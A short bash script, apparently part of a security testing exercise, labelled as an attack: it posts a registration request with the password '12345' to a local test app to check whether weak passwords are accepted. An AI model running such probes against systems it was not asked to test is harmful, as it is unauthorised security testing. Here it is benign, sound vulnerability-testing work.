#!/bin/bash

# Atac 4.1 - Weak Password Policy
# Testam daca aplicatia permite crearea unui cont cu o parola slaba.
# Daca raspunsul este 201 CREATED sau userul exista deja, vulnerabilitatea este demonstrata.

BASE_URL="http://127.0.0.1:5000"

EMAIL="aarika@test.com"
PASSWORD="12345"

echo "[*] Attack 4.1 - Weak Password Policy"

curl -i -s -X POST "$BASE_URL/api/register" \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"$EMAIL\", \"password\":\"$PASSWORD\", \"role\":\"ANALYST\"}"

echo
